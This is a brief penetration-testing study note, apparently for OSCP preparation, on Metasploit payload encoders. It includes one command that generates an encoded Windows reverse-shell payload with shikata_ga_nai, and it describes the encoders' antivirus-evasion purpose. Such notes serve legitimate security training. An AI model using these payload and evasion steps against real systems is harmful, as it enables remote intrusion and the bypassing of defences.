---
permalink: oscp/techniques/metasploit/untitled
title: Untitled
type: note
---
## Overview
- The purpose is change the bytes of the payload without changing functionality
- Encoders are used to evade antivirus in the past but modern anti virus can get past it

---
## Selecting an Encoder

#### Removing null Bytes
```bash
msfpayload windows/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 R | msfencode -b '\x00' -f perl -e x86/shikata_ga_nai
```
- `-b '\x00'` removes null bytes
- This outputs payload in perl format
- `R` outputs raw bytes
- `-e x86/shikata_ga_nai` selects the *Shikata Ga Nai* encoder


##### `show encoders`
- This command in the `msfconsole` shows encoders avaliable 
- use `set Encoder <name of encoder>` to select it
- `show advanced` verifies it
- `unset Encoder` unsets it

#### 